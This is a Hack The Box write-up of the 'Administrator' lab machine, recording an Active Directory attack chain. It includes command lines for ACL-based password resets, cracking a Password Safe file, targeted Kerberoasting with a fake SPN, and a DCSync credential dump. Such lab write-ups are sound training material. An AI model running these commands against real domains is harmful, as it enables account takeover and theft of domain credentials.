---
title: "HTB Administrator - Writeup"
date: 2026-12-02
summary: "Active Directory ACLs, Password Safe, targeted Kerberoasting and DCSync."
category: "Hack The Box"
os: "Windows"
difficulty: "Medium"
tags: ["Active Directory", "BloodHound", "Kerberoasting", "DCSync"]
status: "retired"
draft: false
---

![Administrator machine icon](../../images/administrator/machine-icon.png)

## Enumeration

I started with the supplied lab account, `olivia`, and scanned the available services.

```bash
nmap 10.129.50.195 -Pn -sV -p- -T 5
nmap 10.129.50.195 -Pn -sVC -p21,53,88,135,139,389,445,593,636,3268,3269,5985,9389,47001,53435 -T 5
```

```text
Nmap scan report for 10.129.50.195
Host is up (0.19s latency).
Not shown: 65509 closed tcp ports (reset)
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-08-19 01:51:23Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn    Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
<snip>
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```


FTP enumeration with Olivia did not reveal any useful files. SMB only exposed the default shares, and I had no access to `ADMIN$` or `C$`. RPC allowed me to enumerate users and groups.

```bash
rpcclient $> enumdomusers
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[olivia] rid:[0x454]
user:[michael] rid:[0x455]
user:[benjamin] rid:[0x456]
user:[emily] rid:[0x458]
user:[ethan] rid:[0x459]
user:[alexander] rid:[0xe11]
user:[emma] rid:[0xe12]
```
```bash
rpcclient $> enumdomgroups
group:[Enterprise Read-only Domain Controllers] rid:[0x1f2]
group:[Domain Admins] rid:[0x200]
group:[Domain Users] rid:[0x201]
group:[Domain Guests] rid:[0x202]
group:[Domain Computers] rid:[0x203]
group:[Domain Controllers] rid:[0x204]
group:[Schema Admins] rid:[0x206]
group:[Enterprise Admins] rid:[0x207]
group:[Group Policy Creator Owners] rid:[0x208]
group:[Read-only Domain Controllers] rid:[0x209]
group:[Cloneable Domain Controllers] rid:[0x20a]
group:[Protected Users] rid:[0x20d]
group:[Key Admins] rid:[0x20e]
group:[Enterprise Key Admins] rid:[0x20f]
group:[DnsUpdateProxy] rid:[0x44e]
```

I queried the individual accounts with `queryuser` and enumerated domain groups with `enumdomgroups`. Those queries did not identify a direct route, so I moved to BloodHound and bloodyAD to inspect effective permissions instead of listing more account properties.

## Active Directory ACLs

BloodHound showed that Olivia had `GenericAll` over Michael. The bloodyAD enumeration also showed write permissions on Michael's object.

```text
distinguishedName: CN=Michael Williams,CN=Users,DC=administrator,DC=htb
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE
```

![BloodHound GenericAll edge from Olivia to Michael](../../images/administrator/01-olivia-michael.png)

Michael in turn had `ForceChangePassword` over Benjamin.

![BloodHound ForceChangePassword edge from Michael to Benjamin](../../images/administrator/02-michael-benjamin.png)

I followed these two ACL edges in the lab, resetting the accounts in sequence and checking the resulting SMB authentication with NetExec.

Changing michael's password using net rpc
```bash
net rpc password michael '<redacted>' -U administrator.htb/Olivia%'<redacted>' -S 10.129.50.195
```
changing Benjamin’s password 
```bash
net rpc password benjamin '<redacted>' -U administrator.htb/michael%'<redacted>' -S 10.129.50.195
```

```text
SMB         10.129.50.195   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.50.195   445    DC               [+] administrator.htb\michael:<redacted>
SMB         10.129.50.195   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.50.195   445    DC               [+] administrator.htb\benjamin:<redacted>
```

## FTP and Password Safe

Benjamin was a member of `Share Moderators`, but SMB enumeration still did not reveal any additional accessible shares. I revisited FTP with the new account and found a Password Safe database.

```text
Connected to 10.129.50.195.
220 Microsoft FTP Service
331 Password required
230 User logged in.
Remote system type is Windows_NT.
200 Type set to I.
ftp> ls
229 Entering Extended Passive Mode (|||62382|)
150 Opening ASCII mode data connection.
10-05-24  09:13AM                  952 Backup.psafe3
226 Transfer complete.
```

I downloaded `Backup.psafe3` and tested its password offline with John the Ripper. The database opened successfully.

```bash
pwsafe2john Backup.psafe3 > backup.hash
john backup.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

```text
Loaded 1 password hash (pwsafe, Password Safe [SHA256 256/256 AVX2 8x])
Cost 1 (iteration count) is 2048 for all loaded hashes
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
<redacted>     (Backu)
<snip>
Session completed.
```

![Password Safe database containing three domain accounts](../../images/administrator/03-password-safe.png)

The database contained credentials for `alexander`, `emily` and `emma`. I returned to BloodHound to see which of these accounts could move the attack forward.

## Targeted Kerberoasting

Emily had `GenericWrite` over Ethan.

![BloodHound GenericWrite edge from Emily to Ethan](../../images/administrator/04-emily-ethan.png)

Ethan was particularly interesting because BloodHound showed the replication permissions needed for DCSync on the domain.

![BloodHound replication rights held by Ethan](../../images/administrator/05-replication-rights.png)

I used Emily's object-write permission to assign a temporary service principal name to Ethan. This made it possible to request a service ticket encrypted with Ethan's account key. I used Impacket's GetUserSPNs and tested the recovered ticket offline using Hashcat's Kerberos TGS-REP mode ( -m 13100 ).

Setting the SPN
```bash
bloodyAD -u emily -p '<redacted>' -d administrator.htb -H 10.129.50.195 set object "CN=Ethan Hunt,CN=Users,DC=administrator,DC=htb" servicePrincipalName -v "fake/fake.administrator.htb" 
[+] CN=Ethan Hunt,CN=Users,DC=administrator,DC=htb's servicePrincipalName has been updated
```

Getting the TGS

```bash
impacket-GetUserSPNs -dc-ip 10.129.50.195 administrator.htb/emily -request-user ethan
```

```text
ServicePrincipalName         Name   MemberOf  PasswordLastSet             LastLogon  Delegation
---------------------------  -----  --------  --------------------------  ---------  ----------
fake/fake.administrator.htb  ethan            2024-10-12 20:52:14.117811  <never>
[-] CCache file is not found. Skipping...
$krb5tgs$23$*ethan$ADMINISTRATOR.HTB$administrator.htb/ethan*$fbbbfxxxxxxxxxxxxxxxxxxxxxxxxxxx$<snip>
```

```text
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
<snip>
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

The password was recovered, confirming access to Ethan's account.

## Domain compromise

Ethan's `GetChanges` and `GetChangesAll` rights allowed replication of sensitive directory data. I validated this in the lab using Impacket secretsdump. Although RemoteOperations failed with access denied, the directory replication operation succeeded.

```text
[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3bxxxxxxxxxxxxxxxxxxxxxxxxxxx:3dc55xxxxxxxxxxxxxxxxxxxxxxxxxxx:::
<snip>
[*] Kerberos keys grabbed
<snip>
[*] Cleaning up...
```

I authenticated as Administrator with the recovered NT hash and successfully read the flag.
